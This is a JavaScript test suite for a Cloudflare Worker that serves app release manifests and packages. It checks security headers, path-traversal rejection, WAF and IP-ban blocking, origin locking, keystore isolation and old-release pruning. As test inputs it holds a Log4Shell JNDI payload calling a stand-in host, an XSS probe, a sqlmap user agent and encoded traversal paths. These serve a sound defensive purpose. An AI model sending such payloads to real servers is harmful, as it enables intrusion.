import assert from 'node:assert/strict';
import worker from './worker.mjs';
import { pruneOldR2Objects, selectKeysToDelete } from './prune-old-releases.mjs';

function makeMockR2(entries) {
  const map = new Map(Object.entries(entries));
  return {
    async get(key) {
      const item = map.get(key);
      if (!item) return null;
      const bytes = typeof item.body === 'string' ? new TextEncoder().encode(item.body) : item.body;
      return {
        body: bytes,
        size: bytes.byteLength,
        httpEtag: item.etag || '"mock-etag"',
        httpMetadata: item.contentType ? { contentType: item.contentType } : {},
      };
    },
    async head(key) {
      const item = map.get(key);
      if (!item) return null;
      const bytes = typeof item.body === 'string' ? new TextEncoder().encode(item.body) : item.body;
      return {
        size: bytes.byteLength,
        httpEtag: item.etag || '"mock-etag"',
        httpMetadata: item.contentType ? { contentType: item.contentType } : {},
      };
    },
  };
}

const env = {
  RELEASES: makeMockR2({
    'v2/latest.json': { body: JSON.stringify({ version: '2.0.0' }), etag: '"v2-manifest"' },
    'v2/packages/ClipDownloader-2.0.0-x64.nsis.zip': { body: new Uint8Array([1, 2, 3, 4]), etag: '"v2-pkg"' },
    'android/latest.json': { body: JSON.stringify({ version: '2.1.0' }), etag: '"android-manifest"' },
    'android/packages/Clip-Downloader-2.1.0-android.apk': { body: new Uint8Array([5, 6, 7, 8, 9]), etag: '"android-apk"' },
    'engine/latest.json': { body: JSON.stringify({ version: '2026.11.20', sha256: 'a'.repeat(64) }), etag: '"eng-manifest"' },
    'engine/clip-engine-2026.11.20.exe': { body: new Uint8Array([9, 8, 7]), etag: '"eng-bin"' },
  }),
};

async function call(path, method = 'GET') {
  return worker.fetch(new Request(`https://autodownloader-r2.example.workers.dev${path}`, { method }), env);
}

// 1. Health check
let res = await call('/health');
assert.equal(res.status, 200);
assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
assert.equal(res.headers.get('content-security-policy'), "default-src 'none'; frame-ancestors 'none'");
assert.deepEqual(await res.json(), { service: 'autodownloader-r2', ok: true });

// 2. Method enforcement
res = await call('/v2/latest.json', 'POST');
assert.equal(res.status, 405);
assert.equal(res.headers.get('allow'), 'GET, HEAD');

// 3. Manifests (no-store)
res = await call('/v2/latest.json');
assert.equal(res.status, 200);
assert.equal(res.headers.get('cache-control'), 'no-store');
assert.equal((await res.json()).version, '2.0.0');

res = await call('/android/latest.json');
assert.equal(res.status, 200);
assert.equal(res.headers.get('cache-control'), 'no-store');
assert.equal(res.headers.get('access-control-allow-origin'), '*');
assert.equal((await res.json()).version, '2.1.0');

res = await call('/engine/latest.json');
assert.equal(res.status, 200);
assert.equal(res.headers.get('cache-control'), 'no-store');
assert.equal((await res.json()).version, '2026.11.20');

// 4. Immutable binary packages (GET and HEAD)
res = await call('/v2/packages/ClipDownloader-2.0.0-x64.nsis.zip');
assert.equal(res.status, 200);
assert.equal(res.headers.get('cache-control'), 'public, max-age=31536000, immutable');
assert.equal(res.headers.get('etag'), '"v2-pkg"');
assert.equal((await res.arrayBuffer()).byteLength, 4);

res = await call('/android/packages/Clip-Downloader-2.1.0-android.apk');
assert.equal(res.status, 200);
assert.equal(res.headers.get('content-type'), 'application/vnd.android.package-archive');
assert.equal(res.headers.get('cache-control'), 'public, max-age=31536000, immutable');
assert.equal((await res.arrayBuffer()).byteLength, 5);

res = await call('/engine/clip-engine-2026.11.20.exe', 'HEAD');
assert.equal(res.status, 200);
assert.equal(res.headers.get('content-length'), '3');
assert.equal(await res.text(), '');

// 5. Missing files return 404
res = await call('/v2/packages/does-not-exist.zip');
assert.equal(res.status, 404);
res = await call('/unknown');
assert.equal(res.status, 404);

// 6. Path traversal and encoded slash rejection
for (const bad of ['/v2/packages/..%2Fsecret.txt', '/v2/packages/sub%2Ffile.zip', '/android/packages/..%2Fevil.apk', '/engine/..%5Csecret.exe', '/v2/packages/.hidden']) {
  res = await call(bad);
  assert.ok(res.status === 400 || res.status === 404, `Expected 400/404 for ${bad}, got ${res.status}`);
}

// 7. Hardened security headers (HSTS + Permissions-Policy + X-Frame-Options)
res = await call('/health');
assert.match(res.headers.get('strict-transport-security') || '', /max-age=31536000/);
assert.match(res.headers.get('permissions-policy') || '', /camera=\(\)/);
assert.equal(res.headers.get('x-frame-options'), 'DENY');

// 8. Edge L7 WAF blocks exploit scanners and injection probes
res = await worker.fetch(new Request('https://autodownloader-r2.example.workers.dev/v2/latest.json', { headers: { 'user-agent': 'sqlmap/1.8' } }), env);
assert.equal(res.status, 403, 'Scanner UA must be blocked with 403');
res = await worker.fetch(new Request('https://autodownloader-r2.example.workers.dev/v2/latest.json?probe=%3Cscript%3Ealert(1)%3C/script%3E'), env);
assert.equal(res.status, 403, 'XSS query probe must be blocked with 403');
res = await worker.fetch(new Request('https://autodownloader-r2.example.workers.dev/v2/latest.json', { headers: { 'user-agent': '${jndi:ldap://evil.invalid/x}' } }), env);
assert.equal(res.status, 403, 'JNDI probe must be blocked with 403');

// 9. CrowdSec KV Bouncer blocks listed attacker IP
const csEnv = { ...env, CROWDSEC_KV: { async get(k) { return k === '198.51.100.99' ? 'ban' : null; } } };
res = await worker.fetch(new Request('https://autodownloader-r2.example.workers.dev/v2/latest.json', { headers: { 'cf-connecting-ip': '198.51.100.99' } }), csEnv);
assert.equal(res.status, 403, 'CrowdSec banned IP must be rejected with 403');

// 10. SafeLine Origin Lock rejects direct origin bypass while allowing /health and valid gateway header
const slEnv = { ...env, SAFELINE_ORIGIN_SECRET: 'r2-safeline-origin-lock-test-secret-987654' };
assert.equal((await worker.fetch(new Request('https://autodownloader-r2.example.workers.dev/health'), slEnv)).status, 200);
assert.equal((await worker.fetch(new Request('https://autodownloader-r2.example.workers.dev/v2/latest.json'), slEnv)).status, 403);
assert.equal((await worker.fetch(new Request('https://autodownloader-r2.example.workers.dev/v2/latest.json', { headers: { 'x-safeline-origin-secret': slEnv.SAFELINE_ORIGIN_SECRET } }), slEnv)).status, 200);

// 11. Old-release pruning selector & API guardrails
assert.deepEqual(
  selectKeysToDelete({
    prefix: 'v2/packages/',
    keepKeys: ['v2/packages/Clip-Downloader_2.2.0_x64-setup.exe'],
    existingKeys: [
      'v2/packages/Clip-Downloader_2.0.0_x64-setup.exe',
      'v2/packages/Clip-Downloader_2.1.0_x64-setup.exe',
      'v2/packages/Clip-Downloader_2.2.0_x64-setup.exe',
      'v2/latest.json',
      'android/packages/Clip-Downloader-2.1.0-android.apk',
    ],
  }),
  [
    'v2/packages/Clip-Downloader_2.0.0_x64-setup.exe',
    'v2/packages/Clip-Downloader_2.1.0_x64-setup.exe',
  ],
);

assert.throws(
  () =>
    selectKeysToDelete({
      prefix: 'v2/',
      keepKeys: ['v2/packages/Clip-Downloader_2.2.0_x64-setup.exe'],
      existingKeys: ['v2/packages/Clip-Downloader_2.2.0_x64-setup.exe'],
    }),
  /disallowed prefix/i,
);

assert.throws(
  () =>
    selectKeysToDelete({
      prefix: 'android/packages/',
      keepKeys: ['android/packages/Clip-Downloader-2.2.0-android.apk'],
      existingKeys: ['android/packages/Clip-Downloader-2.1.0-android.apk'],
    }),
  /Safety abort/i,
);

{
  const deletedUrls = [];
  let listCalls = 0;
  const mockFetch = async (url, init = {}) => {
    if ((init.method || 'GET') === 'GET') {
      listCalls += 1;
      assert.ok(String(url).includes('per_page=1000'), `Expected per_page=1000 in R2 list URL, got ${url}`);
      assert.ok(!String(url).includes('limit='), `Unexpected legacy limit= param in R2 list URL: ${url}`);
      if (listCalls === 1) {
        return new Response(
          JSON.stringify({
            success: true,
            result: [{ key: 'android/packages/Clip-Downloader-2.0.0-android.apk' }],
            result_info: { is_truncated: true, cursor: 'page-2' },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      return new Response(
        JSON.stringify({
          success: true,
          result: [
            { key: 'android/packages/Clip-Downloader-2.1.0-android.apk' },
            { key: 'android/packages/Clip-Downloader-2.2.0-android.apk' },
          ],
          result_info: { is_truncated: false },
        }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      );
    }
    if (init.method === 'DELETE') {
      deletedUrls.push(String(url));
      return new Response(JSON.stringify({ success: true }), { status: 200 });
    }
    return new Response('Method Not Allowed', { status: 405 });
  };

  const pruneResult = await pruneOldR2Objects({
    accountId: '9896a4c0c345223437f41149b497c25e',
    apiToken: 'test-token-value',
    bucket: 'autodownloader',
    prefix: 'android/packages/',
    keepKeys: ['android/packages/Clip-Downloader-2.2.0-android.apk'],
    fetchImpl: mockFetch,
  });

  assert.equal(listCalls, 2);
  assert.deepEqual(pruneResult.deleted, [
    'android/packages/Clip-Downloader-2.0.0-android.apk',
    'android/packages/Clip-Downloader-2.1.0-android.apk',
  ]);
  assert.equal(deletedUrls.length, 2);
  assert.ok(deletedUrls[0].endsWith('/objects/android/packages/Clip-Downloader-2.0.0-android.apk'));
}

// Verify private Android signing keystore vault path is strictly blocked (404) on the public R2 Worker
{
  const vaultEnv = {
    RELEASES: {
      async get(key) {
        if (key === 'private/android-signing/release-keystore.v1.enc') {
          return {
            body: '{"ciphertext":"secret"}',
            size: 25,
            httpEtag: '"secret"',
            httpMetadata: { contentType: 'application/json' },
          };
        }
        return null;
      },
      async head() {
        return null;
      },
    },
  };
  const res = await worker.fetch(
    new Request('https://autodownloader-r2.digital-world-9896a4.workers.dev/private/android-signing/release-keystore.v1.enc'),
    vaultEnv,
  );
  assert.equal(res.status, 404);
}

console.log('PASS R2 update & engine proxy worker checks (including HSTS, Edge L7 WAF, CrowdSec bouncer, SafeLine origin-lock, private vault isolation, and old-release pruning)');


